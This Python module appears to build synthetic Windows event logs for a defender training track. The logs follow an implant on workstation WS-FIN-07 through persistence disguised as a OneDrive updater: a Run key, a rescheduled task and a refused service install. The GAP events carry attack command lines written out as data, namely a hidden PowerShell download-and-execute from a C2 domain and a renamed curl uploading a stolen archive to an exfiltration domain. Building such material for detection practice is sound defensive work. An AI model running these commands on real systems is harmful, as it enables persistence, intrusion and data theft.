"""WS-FIN-07, 18 November 2026, 08:30–10:18 UTC: the persistence slice used by module W8.

W1 found one autostart: the \\UpdSyncTask scheduled task (4698, 08:53:40, logon trigger). After the exfiltration in W7
the implant makes sure it survives a cleanup:

* 10:16:05 it copies itself to %LOCALAPPDATA%\\Microsoft\\OneDrive\\Update\\OneDriveUpdate.exe (a name and folder that
  look like OneDrive's own updater) and at 10:16:20 adds an HKCU Run value "OneDriveUpdate" for it (reg.exe; Sysmon 13);
* 10:16:44 it re-registers \\UpdSyncTask with schtasks /create /f: the logon trigger is replaced by one that repeats every 30 minutes (4702);
* 10:17:30 it tries to create an auto-start service with sc.exe. a.karimova's token is Medium integrity, the call is
  refused: sc.exe exits with 0x5 (access denied) and no 7045 is written.

Around it the same kinds of events are benign: OneDrive's own Run value (08:38, written by OneDrive.exe), the Edge
updater installing its service (7045, SYSTEM, Program Files) and Office's Click-to-Run registering its update task as
SYSTEM. The Task Scheduler operational log is disabled on this host, so only the Security audit events (4698/4702) and
Sysmon describe the tasks. The slice shows Security, System and Sysmon. Synthetic only.
"""
from __future__ import annotations

from app.training.labdata import cds_corp as corp
from app.training.tracks.items import EventSet
from app.training.tracks.windows.hostdata import (
    CONHOST, FQDN, KARIMOVA, SID_KARIMOVA, SID_SYSTEM, WS_FIN_07, _SECURITY_EVENTS, _SYSTEM_EVENTS, process_4688,
    process_4689, service_7045, service_state, sysmon_file, sysmon_registry, task_event, task_xml)
from app.training.tracks.windows.ws_fin_07_process import IMPLANT_PID

_D = "2026-11-18T"
UPD = corp.PAYLOAD["path"]
SYS32 = "C:\\Windows\\System32\\"
CMD = SYS32 + "cmd.exe"
REG = SYS32 + "reg.exe"
SCHTASKS = SYS32 + "schtasks.exe"
SC = SYS32 + "sc.exe"
CONHOST_CMD = r"\??\C:\Windows\system32\conhost.exe 0xffffffff -ForceV1"
FAKE = r"C:\Users\a.karimova\AppData\Local\Microsoft\OneDrive\Update\OneDriveUpdate.exe"
ONEDRIVE = r"C:\Users\a.karimova\AppData\Local\Microsoft\OneDrive\OneDrive.exe"
RUN_KEY = f"HKU\\{SID_KARIMOVA}\\SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run"
RUN_VALUE = "OneDriveUpdate"
RUN_DATA = f'"{FAKE}" /silent'
TASK = corp.SCHEDULED_TASK
SERVICE = "UpdSyncSvc"
EDGE_SVC = "Microsoft Edge Update Service (edgeupdate)"
EDGE_IMAGE = '"C:\\Program Files (x86)\\Microsoft\\EdgeUpdate\\MicrosoftEdgeUpdate.exe" /svc'
OFFICE_TASK = "\\Microsoft\\Office\\Office Automatic Updates 2.0"
OFFICE_C2R = r"C:\Program Files\Common Files\Microsoft Shared\ClickToRun\OfficeC2RClient.exe"
SYSTEM = {"user": "WS-FIN-07$", "sid": SID_SYSTEM, "logon_id": "0x3E7"}

COPY_CMD = f'copy /y "{UPD}" "{FAKE}"'
REG_CMD = f'reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v {RUN_VALUE} /t REG_SZ /d "\\"{FAKE}\\" /silent" /f'
REG_CHILD = (f'reg  add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v {RUN_VALUE} /t REG_SZ '
             f'/d "\\"{FAKE}\\" /silent" /f')
TASK_CMD = f'schtasks /create /tn UpdSyncTask /tr "{UPD}" /sc minute /mo 30 /f'
TASK_CHILD = f'schtasks  /create /tn UpdSyncTask /tr "{UPD}" /sc minute /mo 30 /f'
SC_CMD = f'sc create {SERVICE} binPath= "{UPD}" start= auto DisplayName= "Update Sync Service"'
SC_CHILD = f'sc  create {SERVICE} binPath= "{UPD}" start= auto DisplayName= "Update Sync Service"'

# (time, cmd pid, command, child image, child pid, child command line, child exit status, cmd exit status)
IMPLANT = (
    ("10:16:05.110", 8440, COPY_CMD, "", 0, "", "", "0x0"),
    ("10:16:20.402", 8472, REG_CMD, REG, 8488, REG_CHILD, "0x0", "0x0"),
    ("10:16:44.615", 8504, TASK_CMD, SCHTASKS, 8520, TASK_CHILD, "0x0", "0x0"),
    ("10:17:30.208", 8560, SC_CMD, SC, 8576, SC_CHILD, "0x5", "0x5"),
)


def _t(base: str, ms: int) -> str:
    h, m, rest = base.split(":")
    total = (int(h) * 3600 + int(m) * 60) * 1000 + round(float(rest) * 1000) + ms
    s, ms_ = divmod(total, 1000)
    return f"{_D}{s // 3600:02d}:{s // 60 % 60:02d}:{s % 60:02d}.{ms_:03d}Z"


NEW_TASK = task_xml(TASK, command=UPD, user_id=SID_KARIMOVA,
                    triggers="<TimeTrigger><Repetition><Interval>PT30M</Interval><StopAtDurationEnd>false</StopAtDurationEnd>"
                             "</Repetition><StartBoundary>2026-11-18T14:16:00</StartBoundary><Enabled>true</Enabled>"
                             "</TimeTrigger>")
OFFICE_XML = task_xml(OFFICE_TASK, command=OFFICE_C2R, arguments="/frequentupdate SCHEDULEDTASK displaylevel=False",
                      user_id="S-1-5-18", logon_type="ServiceAccount", run_level="HighestAvailable", author="Microsoft Office",
                      description="This task ensures that your Microsoft Office installation can check for updates.",
                      triggers="<CalendarTrigger><StartBoundary>2026-11-18T03:00:00</StartBoundary><ScheduleByDay>"
                               "<DaysInterval>1</DaysInterval></ScheduleByDay><RandomDelay>PT1H</RandomDelay></CalendarTrigger>")


# 10:06–10:15 (W6, W7): the implant's processes between W5's and this slice. They are numbered here, together with this
# slice, so that the Security record IDs stay in time order; only the capstone (W10) shows them.
V2_CMD = ('powershell.exe -Version 2 -NoP -NonI -W Hidden -c "IEX (New-Object Net.WebClient).DownloadString('
          f"'ht'+'tp://{corp.C2_DOMAIN}/s/r.ps1')\"")
PS51_CMD = V2_CMD.replace("-Version 2 ", "")
POWERSHELL = SYS32 + "WindowsPowerShell\\v1.0\\powershell.exe"
CURL = SYS32 + "curl.exe"
LIB = "C:\\Users\\Public\\Libraries\\"
_IMPLANT = dict(parent=UPD, ppid=IMPLANT_PID)
GAP = (
    ("4688", _D + "10:06:58.395Z", dict(image=POWERSHELL, pid=8196, command_line=V2_CMD, **_IMPLANT)),
    ("4688", _D + "10:06:58.404Z", dict(image=CONHOST, pid=8204, parent=POWERSHELL, ppid=8196, command_line=CONHOST_CMD)),
    ("4689", _D + "10:06:59.020Z", dict(image=POWERSHELL, pid=8196)),
    ("4688", _D + "10:07:05.083Z", dict(image=POWERSHELL, pid=8212, command_line=PS51_CMD, **_IMPLANT)),
    ("4688", _D + "10:07:05.092Z", dict(image=CONHOST, pid=8220, parent=POWERSHELL, ppid=8212, command_line=CONHOST_CMD)),
    ("4689", _D + "10:09:41.304Z", dict(image=POWERSHELL, pid=8212)),
    ("4688", _D + "10:10:20.498Z", dict(image=CMD, pid=8300, command_line=f"C:\\Windows\\system32\\cmd.exe /c copy "
                                       f"\\\\SRV-FS-01.cdslab.example\\Backup$\\fin_q4.zip {LIB}q4.bin", **_IMPLANT)),
    ("4688", _D + "10:10:20.507Z", dict(image=CONHOST, pid=8308, parent=CMD, ppid=8300, command_line=CONHOST_CMD)),
    ("4689", _D + "10:10:26.918Z", dict(image=CMD, pid=8300)),
    ("4688", _D + "10:11:40.205Z", dict(image=CMD, pid=8352, command_line=f"C:\\Windows\\system32\\cmd.exe /c copy {CURL} "
                                       f"{LIB}msedgeupd.exe", **_IMPLANT)),
    ("4688", _D + "10:11:40.214Z", dict(image=CONHOST, pid=8360, parent=CMD, ppid=8352, command_line=CONHOST_CMD)),
    ("4689", _D + "10:11:40.406Z", dict(image=CMD, pid=8352)),
    ("4688", _D + "10:11:52.111Z", dict(image=LIB + "msedgeupd.exe", pid=8376, command_line=f'"{LIB}msedgeupd.exe" -s -T '
                                       f"{LIB}q4.bin https://{corp.EXFIL_DOMAIN}/u/7f3a", **_IMPLANT)),
    ("4689", _D + "10:14:47.910Z", dict(image=LIB + "msedgeupd.exe", pid=8376)),
    ("4688", _D + "10:14:50.207Z", dict(image=CMD, pid=8412, command_line=f"C:\\Windows\\system32\\cmd.exe /c del /f /q "
                                       f"{LIB}q4.bin {LIB}msedgeupd.exe", **_IMPLANT)),
    ("4688", _D + "10:14:50.216Z", dict(image=CONHOST, pid=8420, parent=CMD, ppid=8412, command_line=CONHOST_CMD)),
    ("4689", _D + "10:14:50.424Z", dict(image=CMD, pid=8412)),
)
FIRST_RID = 52356


def _security():
    rows = list(GAP)
    for t, pid, command, child, cpid, child_cmd, child_status, status in IMPLANT:
        rows.append(("4688", _t(t, 0), dict(image=CMD, pid=pid, parent=UPD, ppid=IMPLANT_PID,
                                            command_line=f"C:\\Windows\\system32\\cmd.exe /c {command}")))
        rows.append(("4688", _t(t, 9), dict(image=CONHOST, pid=pid + 8, parent=CMD, ppid=pid, command_line=CONHOST_CMD)))
        end = 140
        if child:
            rows.append(("4688", _t(t, 38), dict(image=child, pid=cpid, parent=CMD, ppid=pid, command_line=child_cmd)))
            rows.append(("4689", _t(t, 96), dict(image=child, pid=cpid, status=child_status)))
            end = 120
        rows.append(("4689", _t(t, end), dict(image=CMD, pid=pid, status=status)))
    rows.append(("4702", _D + "10:16:44.671Z", {}))
    rows.append(("4698", _D + "10:12:31.044Z", {}))
    rows.sort(key=lambda r: r[1])
    gap_times = {t for _, t, _ in GAP}
    gap, out = [], []
    for i, (kind, t, kw) in enumerate(rows):
        rid = FIRST_RID + i
        if kind == "4702":
            e = task_event(rid, t, 4702, name=TASK, content=NEW_TASK, client_pid=8520, parent_pid=8504)
        elif kind == "4698":
            e = task_event(rid, t, 4698, name=OFFICE_TASK, content=OFFICE_XML, client_pid=3180, parent_pid=812, **SYSTEM)
        else:
            e = process_4688(rid, t, **kw) if kind == "4688" else process_4689(rid, t, **kw)
        (gap if t in gap_times else out).append(e)
    w1_task = next(e for e in _SECURITY_EVENTS if e.eid == 4698)
    return (w1_task, *out), tuple(gap)


_SYSTEM = (
    *_SYSTEM_EVENTS,
    service_7045(18840, _D + "09:31:05.227Z", name=EDGE_SVC, image=EDGE_IMAGE),
    service_state(18841, _D + "09:31:05.612Z", EDGE_SVC, "running"),
    service_state(18842, _D + "09:31:40.090Z", EDGE_SVC, "stopped"),
)

_SYSMON = (
    sysmon_registry(7712, _D + "08:38:20.318Z", image=ONEDRIVE, pid=4120, key=f"{RUN_KEY}\\OneDrive",
                    details=f'"{ONEDRIVE}" /background', user=KARIMOVA),
    sysmon_file(7902, _D + "10:16:05.214Z", image=CMD, pid=8440, target=FAKE),
    sysmon_registry(7905, _D + "10:16:20.471Z", image=REG, pid=8488, key=f"{RUN_KEY}\\{RUN_VALUE}", details=RUN_DATA,
                    user=KARIMOVA),
)

_SLICE_SECURITY, GAP_SECURITY = _security()

WS_FIN_07_PERSISTENCE = EventSet(
    computer=FQDN, utc_offset=WS_FIN_07.utc_offset, tz_name=WS_FIN_07.tz_name, logs=WS_FIN_07.logs,
    events=tuple(sorted(_SLICE_SECURITY + _SYSTEM + _SYSMON, key=lambda e: e.time)),
    note="WS-FIN-07, 18.11.2026, 08:30–10:18 UTC. Simulyator Security (yalnız 4698/4702 və implantın 10:16–10:17 "
         "prosesləri), System və Sysmon (registry və fayl) hadisələrini göstərir. TaskScheduler/Operational bu hostda "
         "söndürülüb.",
)

__all__ = ["WS_FIN_07_PERSISTENCE", "GAP_SECURITY", "FAKE", "RUN_VALUE", "RUN_DATA", "TASK", "SERVICE", "NEW_TASK"]
